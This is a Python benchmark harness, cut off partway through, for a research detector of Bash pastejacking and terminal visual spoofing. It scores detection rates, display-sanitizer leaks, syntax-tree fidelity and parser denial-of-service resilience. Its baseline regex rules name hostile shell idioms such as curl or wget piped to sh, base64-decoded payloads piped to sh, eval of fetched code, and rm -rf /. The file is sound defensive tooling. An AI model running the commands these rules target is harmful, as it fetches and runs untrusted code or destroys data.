#!/usr/bin/env python3
"""
HearthShell Cycle 2 (Pillar A: H1 & H2) — Arena Evaluation & Performance Benchmark Harness
===========================================================================================
Evaluates HearthShell Pillar A (`analyze_pillar_a`, `parse_bash`, `hs_lex_core.c`) across:
  - dev_A   (seed=42, variant=A)
  - dev_B   (seed=42, variant=B)
  - blind_B (seed=20261219, variant=B)

Measures:
  H1:
    - Category 1 Pastejacking & Visual-Spoofing TPR across dev_A, dev_B, blind_B
    - dev_B vs blind_B TPR variance (target <= 1.0 pp)
    - Zero raw ANSI / BiDi / Unicode Tag / C0 / C1 / CR / Pango leaks in safe_display
    - Category 4 Benign Negative-Control FPR (>= 30 controls incl. intl UTF-8 & trailing LF)
      with exact Clopper-Pearson 95% confidence bounds
    - Baseline Lift Comparison on EXACT SAME dev_B & blind_B attacks:
        (a) Real upstream HearthAV/hearthprobe.py (`scan_bytes` / `inspect_bytes`, read-only import)
        (b) Realistic ShellCheck static lint baseline
        (c) Naive regex security filter baseline
  H2:
    - Category 2 Golden Bash AST structural fidelity pass rate (>= 50 fixtures)
    - Category 3 Parser-DoS bomb resilience (>= 12 bombs: 0 crashes, 0 RecursionError, 0 hangs)
    - Native C11 `hs_bench_batch` p50/p95/p99 latency (ms & us, target < 1.0 ms p99)
    - Full Pillar A (Python + C11) p50/p95/p99 latency
    - C11 ASan + UBSan + LeakSanitizer verification pass over ALL dev_B + blind_B + DoS inputs

Saves complete machine-readable scorecard to:
  research_bash_inspector/reports/cycle2_arena_scorecard_initial.json
"""

from __future__ import annotations

import argparse
import json
import math
import os
import re
import signal
import statistics
import struct
import subprocess
import sys
import tempfile
import time
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

# ---------------------------------------------------------------------------
# Workspace Paths & Clean Read-Only Imports
# ---------------------------------------------------------------------------
ARENA_DIR = Path(__file__).resolve().parent
RESEARCH_DIR = ARENA_DIR.parent
REPO_ROOT = RESEARCH_DIR.parent
BLUE_DIR = RESEARCH_DIR / "blue"
RED_DIR = RESEARCH_DIR / "red"
REPORTS_DIR = RESEARCH_DIR / "reports"
HEARTHAV_DIR = REPO_ROOT / "HearthAV"
SCORECARD_PATH = REPORTS_DIR / "cycle2_arena_scorecard_initial.json"

for _p in (str(BLUE_DIR), str(RED_DIR)):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import gen_despoof_ast_arena as arena_gen  # noqa: E402
import hearthshell_lex as hs_lex  # noqa: E402
import hearthshell_parser as hs_parser  # noqa: E402


# ---------------------------------------------------------------------------
# Exact Clopper-Pearson Confidence Intervals (with stdlib fallback)
# ---------------------------------------------------------------------------
def _binom_cdf_tail_upper(k: int, n: int, p: float) -> float:
    """P(X <= k) for X ~ Binomial(n, p)."""
    if p <= 0.0:
        return 1.0
    if p >= 1.0:
        return 0.0 if k < n else 1.0
    total = 0.0
    log_p = math.log(p)
    log_q = math.log1p(-p)
    for i in range(k + 1):
        log_c = math.lgamma(n + 1) - math.lgamma(i + 1) - math.lgamma(n - i + 1)
        total += math.exp(log_c + i * log_p + (n - i) * log_q)
    return min(1.0, max(0.0, total))


def _binom_cdf_tail_lower(k: int, n: int, p: float) -> float:
    """P(X >= k) for X ~ Binomial(n, p)."""
    if p <= 0.0:
        return 0.0 if k > 0 else 1.0
    if p >= 1.0:
        return 1.0
    total = 0.0
    log_p = math.log(p)
    log_q = math.log1p(-p)
    for i in range(k, n + 1):
        log_c = math.lgamma(n + 1) - math.lgamma(i + 1) - math.lgamma(n - i + 1)
        total += math.exp(log_c + i * log_p + (n - i) * log_q)
    return min(1.0, max(0.0, total))


def clopper_pearson(k: int, n: int, alpha: float = 0.05) -> dict[str, float]:
    """Compute exact Clopper-Pearson 95% two-sided CI and one-sided upper bound."""
    if n <= 0:
        return {
            "rate": 0.0,
            "ci95_low": 0.0,
            "ci95_high": 1.0,
            "ucb95_one_sided": 1.0,
        }

    rate = k / n

    # Exact closed forms for edge cases; bisection otherwise (matches scipy.stats.beta.ppf to 1e-12)
    def solve_upper(target_alpha: float) -> float:
        if k >= n:
            return 1.0
        if k == 0:
            return 1.0 - (target_alpha ** (1.0 / n))
        lo, hi = rate, 1.0
        for _ in range(80):
            mid = 0.5 * (lo + hi)
            if _binom_cdf_tail_upper(k, n, mid) > target_alpha:
                lo = mid
            else:
                hi = mid
        return 0.5 * (lo + hi)

    def solve_lower(target_alpha: float) -> float:
        if k <= 0:
            return 0.0
        if k >= n:
            return target_alpha ** (1.0 / n)
        lo, hi = 0.0, rate
        for _ in range(80):
            mid = 0.5 * (lo + hi)
            if _binom_cdf_tail_lower(k, n, mid) > target_alpha:
                hi = mid
            else:
                lo = mid
        return 0.5 * (lo + hi)

    ci_lo = solve_lower(alpha / 2.0)
    ci_hi = solve_upper(alpha / 2.0)
    ucb_1s = solve_upper(alpha)
    return {
        "rate": round(rate, 6),
        "ci95_low": round(ci_lo, 6),
        "ci95_high": round(ci_hi, 6),
        "ucb95_one_sided": round(ucb_1s, 6),
    }


def percentile_sorted(vals: list[float], pct: float) -> float:
    """Nearest-rank percentile on a non-empty list of floats."""
    if not vals:
        return 0.0
    s = sorted(vals)
    idx = min(len(s) - 1, max(0, int(math.ceil((pct / 100.0) * len(s))) - 1))
    return s[idx]


# ---------------------------------------------------------------------------
# Safe Display Zero-Leak Verifier (H1)
# ---------------------------------------------------------------------------
_VALID_XML_ENTITY_RE = re.compile(r"&(?:amp|lt|gt|quot|apos|#\d+|#x[0-9a-fA-F]+);")


def audit_safe_display(
    safe_utf8: str,
    safe_pango: str,
    forbidden_substrings: list[str] | None = None,
) -> list[str]:
    """Return list of raw escape/control/BiDi/Tag/Pango leak violations (empty == 0 leaks)."""
    leaks: list[str] = []

    def check_common(text: str, label: str) -> None:
        for idx, ch in enumerate(text):
            cp = ord(ch)
            if ch == "\x1b":
                leaks.append(f"{label}:raw_ESC_at_{idx}")
            elif ch == "\r":
                leaks.append(f"{label}:raw_CR_at_{idx}")
            elif ch == "\x00":
                leaks.append(f"{label}:raw_NUL_at_{idx}")
            elif ch in ("\x0b", "\x0c"):
                leaks.append(f"{label}:raw_VT_FF_U+{cp:04X}_at_{idx}")
            elif cp < 0x20 and ch not in ("\n", "\t"):
                leaks.append(f"{label}:raw_C0_U+{cp:04X}_at_{idx}")
            elif cp == 0x7F:
                leaks.append(f"{label}:raw_DEL_at_{idx}")
            elif 0x80 <= cp <= 0x9F:
                leaks.append(f"{label}:raw_C1_U+{cp:04X}_at_{idx}")
            elif (0x202A <= cp <= 0x202E) or (0x2066 <= cp <= 0x2069) or cp in (0x200E, 0x200F, 0x061C):
                leaks.append(f"{label}:raw_BiDi_U+{cp:04X}_at_{idx}")
            elif 0xE0000 <= cp <= 0xE007F:
                leaks.append(f"{label}:raw_UnicodeTag_U+{cp:05X}_at_{idx}")
            elif (
                (0x200B <= cp <= 0x200D)
                or (0x2060 <= cp <= 0x2064)
                or (0x206A <= cp <= 0x206F)
                or (0xFE00 <= cp <= 0xFE0F)
                or (0xE0100 <= cp <= 0xE01EF)
                or (0xFFF9 <= cp <= 0xFFFB)
                or cp in (0xFEFF, 0x00AD, 0x034F, 0x180E, 0x115F, 0x1160, 0x3164, 0xFFA0)
            ):
                leaks.append(f"{label}:raw_ZeroWidth_U+{cp:04X}_at_{idx}")
            elif cp in (0x2028, 0x2029):
                leaks.append(f"{label}:raw_UnicodeNewline_U+{cp:04X}_at_{idx}")
            if len(leaks) >= 16:
                return

    check_common(safe_utf8, "safe_utf8")
    check_common(safe_pango, "safe_pango")

    # Pango XML strict metacharacter escaping check
    for idx, ch in enumerate(safe_pango):
        if ch in ("<", ">", '"', "'"):
            leaks.append(f"safe_pango:unescaped_xml_{repr(ch)}_at_{idx}")
            if len(leaks) >= 24:
                break
        elif ch == "&":
            if not _VALID_XML_ENTITY_RE.match(safe_pango, idx):
                leaks.append(f"safe_pango:bare_ampersand_at_{idx}")
                if len(leaks) >= 24:
                    break

    # Specimen-declared forbidden substrings
    if forbidden_substrings:
        for sub in forbidden_substrings:
            if sub in safe_pango:
                leaks.append(f"safe_pango:forbidden_substr_{repr(sub)}")
            # Non-XML control/escape substrings must also be absent from safe_utf8
            if not any(c in sub for c in ("<", ">", "&", '"', "'")):
                if sub in safe_utf8:
                    leaks.append(f"safe_utf8:forbidden_substr_{repr(sub)}")

    return leaks


# ---------------------------------------------------------------------------
# H1 Signal Mapping (Red-Team Expected Signals -> Pillar A Spoof Signals)
# ---------------------------------------------------------------------------
def check_expected_signals(
    expected_signals: list[str],
    report: dict[str, Any],
) -> tuple[list[str], list[str]]:
    """Return (matched_signals, missing_signals) against Pillar A analysis report."""
    sf = set(report.get("spoof_flags", []))
    safe_pango = report.get("visual_forensics", {}).get("safe_display_pango", "")
    matched: list[str] = []
    missing: list[str] = []

    checks = {
        "bracketed_paste_breakout": lambda: "HS_SPOOF_BRACKETED_PASTE_BREAK" in sf,
        "c1_csi": lambda: bool({"HS_SPOOF_ANSI_CSI", "HS_SPOOF_BRACKETED_PASTE_BREAK"} & sf),
        "ansi_csi": lambda: bool(
            {
                "HS_SPOOF_ANSI_CSI",
                "HS_SPOOF_ANSI_CURSOR_ERASE",
                "HS_SPOOF_ANSI_CONCEAL",
                "HS_SPOOF_BRACKETED_PASTE_BREAK",
            }
            & sf
        ),
        "ansi_sgr_conceal": lambda: "HS_SPOOF_ANSI_CONCEAL" in sf,
        "osc52_clipboard": lambda: "HS_SPOOF_OSC52_CLIPBOARD" in sf,
        "osc8_hyperlink": lambda: "HS_SPOOF_OSC8_HYPERLINK" in sf,
        "ansi_osc": lambda: bool(
            {
                "HS_SPOOF_ANSI_OSC",
                "HS_SPOOF_OSC52_CLIPBOARD",
                "HS_SPOOF_OSC8_HYPERLINK",
                "HS_SPOOF_OSC_TITLE",
            }
            & sf
        ),
        "ansi_dcs_apc": lambda: "HS_SPOOF_ANSI_DCS_APC_SOS_PM" in sf,
        "cr_overwrite": lambda: "HS_SPOOF_CR_OVERWRITE" in sf,
        "autoexec_newline": lambda: "HS_SPOOF_AUTOEXEC_NEWLINE" in sf,
        "bidi_override": lambda: "HS_SPOOF_BIDI_OVERRIDE" in sf,
        "unicode_tags": lambda: "HS_SPOOF_UNICODE_TAGS" in sf,
        "zero_width": lambda: "HS_SPOOF_ZERO_WIDTH" in sf,
        "nonstandard_newline": lambda: "HS_SPOOF_NONSTANDARD_NEWLINE" in sf,
        "homoglyph": lambda: "HS_SPOOF_HOMOGLYPH" in sf,
        "horizontal_padding": lambda: "HS_SPOOF_HORIZONTAL_PADDING" in sf,
        "zalgo_combining": lambda: "HS_SPOOF_ZALGO_DOS" in sf,
        "control_char": lambda: "HS_SPOOF_CONTROL_CHAR" in sf,
        "nul_byte": lambda: "HS_SPOOF_NUL_BYTE" in sf,
        "pango_markup_escape": lambda: ("&lt;" in safe_pango and "<" not in safe_pango and ">" not in safe_pango),
    }

    for sig in expected_signals:
        fn = checks.get(sig)
        if fn is not None and fn():
            matched.append(sig)
        else:
            missing.append(sig)
    return matched, missing


# ---------------------------------------------------------------------------
# Baselines for H1 Lift Comparison
# ---------------------------------------------------------------------------
def load_real_hearthprobe() -> Any:
    """Read-only import of upstream HearthAV/hearthprobe.py."""
    if str(HEARTHAV_DIR) not in sys.path:
        sys.path.insert(0, str(HEARTHAV_DIR))
    import hearthprobe  # type: ignore

    return hearthprobe


def eval_hearthprobe_baseline(hp_mod: Any, raw: bytes, spec_id: str) -> dict[str, Any]:
    """Run real upstream HearthAV/hearthprobe.py `scan_bytes` + `inspect_bytes` (in-memory)."""
    vpath = Path(f"{spec_id.lower()}.sh")
    scan_res = hp_mod.scan_bytes(vpath, raw, raw_size=len(raw))
    reasons = hp_mod.inspect_bytes(vpath, raw, raw_size=len(raw))
    sig_codes = [s.get("code", "") for s in scan_res.get("signals", [])]
    # Check whether any HearthProbe signal actually flagged visual spoofing / pastejacking
    spoof_codes = [c for c in sig_codes if any(k in c for k in ("zero_width", "bidi", "ansi", "spoof", "paste", "homoglyph"))]
    return {
        "detected": bool(scan_res.get("detected")),
        "verdict": scan_res.get("verdict"),
        "tier": scan_res.get("tier"),
        "score": scan_res.get("score"),
        "signal_codes": sig_codes,
        "inspect_reasons": reasons,
        "visual_spoof_detected": bool(spoof_codes),
        "elapsed_ms": scan_res.get("elapsed_ms", 0.0),
    }


# Realistic ShellCheck (SC1xxx/SC2xxx static Bash linter) rule emulation:
# ShellCheck is a syntax/style linter, not a visual-spoofing detector. Its rules that fire on
# terminal/Unicode spoofing artifacts are:
#   - SC1017: Literal carriage return (\r)
#   - SC1100: Unicode dash (U+2010..U+2015, U+2212) used in option/flag position
#   - SC1009/SC1072/SC1073: Lex/parse failure on raw NUL byte (0x00)
#   - SC1018: Unicode non-breaking space
_SC_UNICODE_DASH_RE = re.compile(r"(?:^|[\s;|&(])[\u2010-\u2015\u2212][A-Za-z0-9]")


def eval_shellcheck_baseline(raw: bytes) -> dict[str, Any]:
    """Emulate realistic ShellCheck static lint findings relevant to pastejacking."""
    hits: list[str] = []
    if b"\x00" in raw:
        hits.append("SC1072_NUL_BYTE_PARSE_ERR")
    # SC1017: literal carriage return
    if b"\r" in raw:
        hits.append("SC1017_LITERAL_CR")
    text = raw.decode("utf-8", errors="replace")
    if _SC_UNICODE_DASH_RE.search(text):
        hits.append("SC1100_UNICODE_DASH")
    return {
        "detected": bool(hits),
        "rules": hits,
    }


# Naive static regex security filter baseline (typical copy-paste guard / regex AV rule):
# Matches literal single-line curl/wget pipe-to-shell, base64 -d | sh, eval "$(curl...)", rm -rf /
_NAIVE_REGEX_RULES: tuple[tuple[str, re.Pattern[str]], ...] = (
    ("REGEX_CURL_WGET_PIPE_SH", re.compile(r"(?i)\b(?:curl|wget)\b[^\n|;]*\|\s*(?:/bin/|/usr/bin/)?(?:ba|da|z|k)?sh\b")),
    ("REGEX_B64_PIPE_SH", re.compile(r"(?i)\bbase64\s+(?:-d|--decode)\b[^\n|]*\|\s*(?:ba)?sh\b")),
    ("REGEX_EVAL_CURL", re.compile(r"(?i)\beval\s+[\"']?\$\(\s*(?:curl|wget)\b")),
    ("REGEX_RM_RF_ROOT", re.compile(r"\brm\s+-[a-zA-Z]*r[a-zA-Z]*f[a-zA-Z]*\s+/(?:\s|$)")),
)


def eval_naive_regex_baseline(raw: bytes) -> dict[str, Any]:
    """Evaluate naive regex copy-paste security filter (no despoofing, no AST)."""
    text = raw.decode("utf-8", errors="replace")
    hits = [name for name, pat in _NAIVE_REGEX_RULES if pat.search(text)]
    return {
        "detected": bool(hits),
        "rules": hits,
    }


# ---------------------------------------------------------------------------
# H2 Golden Bash AST Structural Fidelity Evaluator
# ---------------------------------------------------------------------------
_NODE_KIND_ALIASES = {
    "SimpleCommand": "SimpleCommand",
    "Pipeline": "Pipeline",
    "List": "List",
    "Heredoc": "Heredoc",
    "CmdSubst": "CmdSubstPart",
    "ProcSubst": "ProcSubstPart",
    "ArithSubst": "ArithSubstPart",
    "ArithCmd": "ArithCmd",
    "Subshell": "Subshell",
    "BraceGroup": "BraceGroup",
    "CompoundIf": "CompoundIf",
    "CompoundFor": "CompoundFor",
    "CompoundWhileUntil": "CompoundWhileUntil",
    "CompoundCase": "CompoundCase",
    "FunctionDef": "FunctionDef",
    "CondExpr": "CondExpr",
}

_WORD_PART_ALIASES = {
    "Literal": "LiteralPart",
    "SingleQuoted": "SingleQuotedPart",
    "DoubleQuoted": "DoubleQuotedPart",
    "AnsiCQuoted": "AnsiCQuotedPart",
    "LocaleQuoted": "LocaleQuotedPart",
    "VarExpansion": "VarExpansionPart",
    "CmdSubst": "CmdSubstPart",
    "ProcSubst": "ProcSubstPart",
    "ArithSubst": "ArithSubstPart",
    "BraceExpansion": "BraceExpansionPart",
    "Glob": "GlobPart",
}


def _collect_ast_summary(script: hs_parser.Script) -> dict[str, Any]:
    """Walk parsed Bash AST and extract canonical structural summary for golden assertions."""
    main_commands: list[str] = []
    subst_commands: list[str] = []
    node_kinds: set[str] = set()
    word_part_kinds: set[str] = set()
    operators: list[str] = []
    assignments: list[tuple[str, str, str]] = []  # (name, raw_val, static_val)
    redirections: list[tuple[str, str]] = []  # (op, target_static)
    heredocs: list[dict[str, Any]] = []
    param_ops: set[str] = set()

    def walk_parts(parts: list[Any], in_subst: bool) -> bool:
        """Walk word/heredoc parts; returns True if any CmdSubst/ProcSubst encountered."""
        found_subst = False
        for p in parts:
            pname = type(p).__name__
            word_part_kinds.add(pname)
            node_kinds.add(pname)
            if isinstance(p, (hs_parser.DoubleQuotedPart, hs_parser.LocaleQuotedPart)):
                if walk_parts(p.parts, in_subst):
                    found_subst = True
            elif isinstance(p, hs_parser.CmdSubstPart):
                found_subst = True
                walk_node(p.body_ast, in_subst=True)
            elif isinstance(p, hs_parser.ProcSubstPart):
                found_subst = True
                walk_node(p.body_ast, in_subst=True)
            elif isinstance(p, hs_parser.ArithSubstPart):
                for cs in p.embedded_substs:
                    node_kinds.add(type(cs).__name__)
                    word_part_kinds.add(type(cs).__name__)
                    found_subst = True
                    walk_node(cs.body_ast, in_subst=True)
            elif isinstance(p, hs_parser.VarExpansionPart):
                if p.indirect:
                    param_ops.add("indirect")
                if p.operator == ":":
                    param_ops.add("slice")
                elif p.operator == "//":
                    param_ops.add("subst_all")
                elif p.operator in (":-", "-"):
                    param_ops.add("default")
                elif p.operator in (":=", "="):
                    param_ops.add("assign_default")
                elif p.operator in ("^^", "^"):
                    param_ops.add("case_upper")
                elif p.operator in (",,", ","):
                    param_ops.add("case_lower")
                elif p.operator == "@" and p.transform:
                    param_ops.add(f"transform_{p.transform}")
                elif p.operator in ("#", "##"):
                    param_ops.add("trim_prefix")
                elif p.operator in ("%", "%%"):
                    param_ops.add("trim_suffix")
                if p.is_array and p.subscript == "*":
                    param_ops.add("array_star")
                elif p.is_array and p.subscript == "@":
                    param_ops.add("array_at")
                if p.argument_parts:
                    if walk_parts(p.argument_parts, in_subst):
                        found_subst = True
                if p.subscript_parts:
                    if walk_parts(p.subscript_parts, in_subst):
                        found_subst = True
        return found_subst

    def walk_word(w: hs_parser.Word | None, in_subst: bool) -> None:
        if w is None:
            return
        walk_parts(w.parts, in_subst)

    def walk_redirs_and_heredocs(redirs: list[hs_parser.Redirection], hds: list[hs_parser.Heredoc], in_subst: bool) -> None:
        for r in redirs:
            node_kinds.add("Redirection")
            redirections.append((r.operator, r.target.static_text()))
            walk_word(r.target, in_subst)
        for hd in hds:
            node_kinds.add("Heredoc")
            has_cs = walk_parts(hd.body_parts, in_subst=True)
            heredocs.append(
                {
                    "delimiter": hd.delimiter,
                    "quoted": hd.quoted,
                    "strip_tabs": hd.strip_tabs,
                    "has_cmd_subst": has_cs,
                }
            )

    def walk_node(node: Any, in_subst: bool) -> None:
        if node is None:
            return
        nname = type(node).__name__
        node_kinds.add(nname)

        if isinstance(node, hs_parser.Script):
            for st in node.statements:
                walk_node(st, in_subst)
        elif isinstance(node, hs_parser.SimpleCommand):
            for a in node.assignments:
                node_kinds.add("Assignment")
                raw_v = a.value.raw if a.value is not None else ""
                stat_v = a.value.static_text() if a.value is not None else ""
                assignments.append((a.name, raw_v, stat_v))
                walk_word(a.value, in_subst)
                for el in a.array_elements:
                    walk_word(el, in_subst)
                if a.subscript_parts:
                    walk_parts(a.subscript_parts, in_subst)
            if node.words:
                cmd_head = node.words[0].static_text()
                if in_subst:
                    subst_commands.append(cmd_head)
                else:
                    main_commands.append(cmd_head)
                for w in node.words:
                    walk_word(w, in_subst)
            walk_redirs_and_heredocs(node.redirections, node.heredocs, in_subst)
        elif isinstance(node, hs_parser.Pipeline):
            if node.negated:
                operators.append("!")
            operators.extend(node.operators)
            for c in node.commands:
                walk_node(c, in_subst)
        elif isinstance(node, hs_parser.List):
            operators.extend(node.operators)
            if node.background and "&" not in node.operators:
                operators.append("&")
            for item in node.items:
                walk_node(item, in_subst)
        elif isinstance(node, (hs_parser.Subshell, hs_parser.BraceGroup)):
            walk_node(node.body, in_subst)
            walk_redirs_and_heredocs(node.redirections, node.heredocs, in_subst)
        elif isinstance(node, hs_parser.CompoundIf):
            for cond, body in node.branches:
                walk_node(cond, in_subst)
                walk_node(body, in_subst)
            if node.else_body is not None:
                walk_node(node.else_body, in_subst)
            walk_redirs_and_heredocs(node.redirections, node.heredocs, in_subst)
        elif isinstance(node, hs_parser.CompoundFor):
            for w in node.words:
                walk_word(w, in_subst)
            for cs in node.embedded_substs:
                node_kinds.add("CmdSubstPart")
                walk_node(cs.body_ast, in_subst=True)
            walk_node(node.body, in_subst)
            walk_redirs_and_heredocs(node.redirections, node.heredocs, in_subst)
        elif isinstance(node, hs_parser.CompoundWhileUntil):
            walk_node(node.condition, in_subst)
            walk_node(node.body, in_subst)
            walk_redirs_and_heredocs(node.redirections, node.heredocs, in_subst)
        elif isinstance(node, hs_parser.CompoundCase):
            walk_word(node.word, in_subst)
            for arm in node.arms:
                for pat in arm.patterns:
                    walk_word(pat, in_subst)
                walk_node(arm.body, in_subst)
            walk_redirs_and_heredocs(node.redirections, node.heredocs, in_subst)
        elif isinstance(node, hs_parser.FunctionDef):
            walk_node(node.body, in_subst)
            walk_redirs_and_heredocs(node.redirections, node.heredocs, in_subst)
        elif isinstance(node, hs_parser.CondExpr):
            for tok in node.tokens:
                walk_word(tok, in_subst)
            for cs in node.embedded_substs:
                node_kinds.add("CmdSubstPart")
                walk_node(cs.body_ast, in_subst=True)
            walk_redirs_and_heredocs(node.redirections, node.heredocs, in_subst)
        elif isinstance(node, hs_parser.ArithCmd):
            for cs in node.embedded_substs:
                node_kinds.add("CmdSubstPart")
                walk_node(cs.body_ast, in_subst=True)
            walk_redirs_and_heredocs(node.redirections, node.heredocs, in_subst)

    walk_node(script, in_subst=False)

    return {
        "main_commands": main_commands,
        "subst_commands": subst_commands,
        "all_commands": main_commands + subst_commands,
        "node_kinds": sorted(node_kinds),
        "word_part_kinds": sorted(word_part_kinds),
        "operators": operators,
        "assignments": assignments,
        "redirections": redirections,
        "heredocs": heredocs,
        "param_ops": sorted(param_ops),
        "comment_count": len(script.comments),
        "parse_anomalies": list(script.parse_anomalies),
        "budget_exceeded": bool(script.budget_exceeded),
    }


def verify_golden_ast(specimen: dict[str, Any], raw: bytes) -> dict[str, Any]:
    """Verify a single Category 2 Golden Bash AST fixture."""
    exp = specimen["expected_ast"]
    failures: list[str] = []

    try:
        ast = hs_parser.parse_bash(raw)
        summary = _collect_ast_summary(ast)
    except Exception as exc:
        return {
            "id": specimen["id"],
            "construct": exp.get("construct"),
            "passed": False,
            "failures": [f"exception:{type(exc).__name__}:{exc}"],
        }

    # 1. Clean parse
    if exp.get("must_parse_cleanly", True):
        if summary["parse_anomalies"]:
            failures.append(f"unexpected_parse_anomalies:{summary['parse_anomalies']}")
        if summary["budget_exceeded"]:
            failures.append("unexpected_budget_exceeded")

    # 2. Expected main commands (exact sequence check when specified)
    exp_cmds = exp.get("expected_commands", [])
    if exp_cmds:
        if summary["main_commands"] != exp_cmds:
            failures.append(f"commands_mismatch:expected={exp_cmds},got={summary['main_commands']}")

    # 3. Required node kinds
    got_kinds = set(summary["node_kinds"])
    for req_k in exp.get("required_node_kinds", []):
        mapped = _NODE_KIND_ALIASES.get(req_k, req_k)
        if mapped not in got_kinds:
            failures.append(f"missing_node_kind:{req_k}(mapped={mapped})")

    # 4. Expected operators
    got_ops = set(summary["operators"])
    for op in exp.get("expected_operators", []):
        if op not in got_ops:
            failures.append(f"missing_operator:{op}(got={sorted(got_ops)})")

    # 5. Expected assignments
    for req_name, req_val_sub in exp.get("expected_assignments", []):
        if not any(
            an == req_name and (req_val_sub in rv or req_val_sub in sv)
            for an, rv, sv in summary["assignments"]
        ):
            failures.append(f"missing_assignment:{req_name}~{req_val_sub}(got={summary['assignments']})")

    # 6. Expected redirections
    for req_r in exp.get("expected_redirections", []):
        rop = req_r["op"]
        rsub = req_r.get("target_contains")
        ok = any(
            op == rop and (rsub is None or rsub in tgt)
            for op, tgt in summary["redirections"]
        )
        if not ok:
            failures.append(f"missing_redirection:{req_r}(got={summary['redirections']})")

    # 7. Expected heredocs (FIFO exact match)
    exp_hds = exp.get("expected_heredocs", [])
    if exp_hds:
        got_hds = summary["heredocs"]
        if len(got_hds) < len(exp_hds):
            failures.append(f"heredoc_count_mismatch:expected={len(exp_hds)},got={len(got_hds)}")
        else:
            for idx, ehd in enumerate(exp_hds):
                ghd = got_hds[idx]
                for key in ("delimiter", "quoted", "strip_tabs", "has_cmd_subst"):
                    if key in ehd and ghd.get(key) != ehd[key]:
                        failures.append(f"heredoc[{idx}].{key}:expected={ehd[key]},got={ghd.get(key)}")

    # 8. Expected word parts
    got_wp = set(summary["word_part_kinds"])
    for req_wp in exp.get("expected_word_parts", []):
        mapped = _WORD_PART_ALIASES.get(req_wp, req_wp)
        if mapped not in got_wp:
            failures.append(f"missing_word_part:{req_wp}(got={sorted(got_wp)})")

    # 9. Expected command substitution commands
    got_sub_cmds = set(summary["subst_commands"])
    for req_sc in exp.get("expected_cmd_subst_commands", []):
        if req_sc not in got_sub_cmds:
            failures.append(f"missing_cmd_subst_cmd:{req_sc}(got={summary['subst_commands']})")

    # 10. Forbidden commands (must NOT appear anywhere in AST commands)
    all_cmds = set(summary["all_commands"])
    for forb in exp.get("forbidden_commands", []):
        if forb in all_cmds:
            failures.append(f"forbidden_command_executed:{forb}")

    # 11. Expected parameter expansion ops
    got_pops = set(summary["param_ops"])
    for pop in exp.get("expected_param_ops", []):
        if pop not in got_pops:
            failures.append(f"missing_param_op:{pop}(got={sorted(got_pops)})")

    # 12. Expected comments min
    cmin = exp.get("expected_comments_min")
    if cmin is not None and summary["comment_count"] < cmin:
        failures.append(f"comment_count_low:expected>={cmin},got={summary['comment_count']}")

    return {
        "id": specimen["id"],
        "construct": exp.get("construct"),
        "passed": len(failures) == 0,
        "failures": failures,
    }


# ---------------------------------------------------------------------------
# H2 Parser-DoS Bomb Resilience Evaluator
# ---------------------------------------------------------------------------
class _BombTimeoutError(TimeoutError):
    pass


def _alarm_handler(_signum: int, _frame: Any) -> None:
    raise _BombTimeoutError("Single DoS bomb exceeded hard timeout")


def verify_dos_bomb(specimen: dict[str, Any], raw: bytes, timeout_s: int = 5) -> dict[str, Any]:
    """Run analyze_pillar_a on a Category 3 Parser-DoS bomb with hang/crash guards."""
    crashed = False
    recursion_err = False
    hung = False
    err_msg: str | None = None
    safe_leaks: list[str] = []
    report: dict[str, Any] | None = None

    prev_handler = signal.signal(signal.SIGALRM, _alarm_handler)
    signal.alarm(timeout_s)
    t0 = time.perf_counter()
    try:
        report = hs_parser.analyze_pillar_a(raw)
        elapsed_ms = (time.perf_counter() - t0) * 1000.0
    except _BombTimeoutError as exc:
        elapsed_ms = (time.perf_counter() - t0) * 1000.0
        hung = True
        err_msg = str(exc)
    except RecursionError as exc:
        elapsed_ms = (time.perf_counter() - t0) * 1000.0
        crashed = True
        recursion_err = True
        err_msg = f"RecursionError: {exc}"
    except Exception as exc:
        elapsed_ms = (time.perf_counter() - t0) * 1000.0
        crashed = True
        err_msg = f"{type(exc).__name__}: {exc}"
    finally:
        signal.alarm(0)
        signal.signal(signal.SIGALRM, prev_handler)

    if elapsed_ms > 2000.0:
        hung = True

    guard_triggered = False
    guard_evidence: list[str] = []
    if report is not None:
        vf = report["visual_forensics"]
        safe_leaks = audit_safe_display(vf["safe_display_utf8"], vf["safe_display_pango"])
        c11_flags = set(report["c11_forensics"]["flags"])
        spoof_flags = set(report["spoof_flags"])
        anomalies = set(report["parse_anomalies"])
        expected_guard = specimen.get("expected_guard", "")

        if expected_guard == "max_ast_depth":
            guard_triggered = bool(report["budget_exceeded"] or "MAX_AST_DEPTH_EXCEEDED" in anomalies)
        elif expected_guard == "max_tokens":
            guard_triggered = bool(report["budget_exceeded"] or "MAX_TOKENS_EXCEEDED" in anomalies)
        elif expected_guard == "max_input_bytes_truncated":
            guard_triggered = bool(report["truncated_over_256kib"] and "HS_FLAG_TRUNCATED" in c11_flags)
        elif expected_guard == "unclosed_heredoc_or_budget":
            guard_triggered = bool(
                report["budget_exceeded"]
                or "UNCLOSED_HEREDOC" in anomalies
                or "MAX_HEREDOC_BYTES_EXCEEDED" in anomalies
            )
        elif expected_guard == "invalid_utf8_safe":
            guard_triggered = "HS_FLAG_INVALID_UTF8" in c11_flags
        elif expected_guard == "linear_time_no_redos":
            guard_triggered = (not hung) and elapsed_ms < 500.0
        elif expected_guard == "zalgo_combining":
            guard_triggered = "HS_FLAG_ZALGO_DOS" in c11_flags
        elif expected_guard == "long_line_guard":
            guard_triggered = "HS_FLAG_LONG_LINE" in c11_flags
        elif expected_guard == "nul_binary_safe":
            guard_triggered = "HS_FLAG_NUL_BYTE" in c11_flags
        else:
            guard_triggered = True

        guard_evidence = sorted(spoof_flags | anomalies | (c11_flags & {"HS_FLAG_INVALID_UTF8", "HS_FLAG_TRUNCATED"}))

    passed = (not crashed) and (not recursion_err) and (not hung) and (len(safe_leaks) == 0) and guard_triggered
    return {
        "id": specimen["id"],
        "technique": specimen["technique"],
        "byte_len": len(raw),
        "elapsed_ms": round(elapsed_ms, 4),
        "crashed": crashed,
        "recursion_error": recursion_err,
        "hung": hung,
        "error": err_msg,
        "expected_guard": specimen.get("expected_guard"),
        "guard_triggered": guard_triggered,
        "guard_evidence": guard_evidence,
        "safe_display_leaks": len(safe_leaks),
        "passed": passed,
    }


# ---------------------------------------------------------------------------
# C11 ASan + UBSan + LeakSanitizer Verification Pass
# ---------------------------------------------------------------------------
_ASAN_DRIVER_C = r"""
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "hs_lex_core.h"

int main(int argc, char **argv) {
    if (argc != 2) {
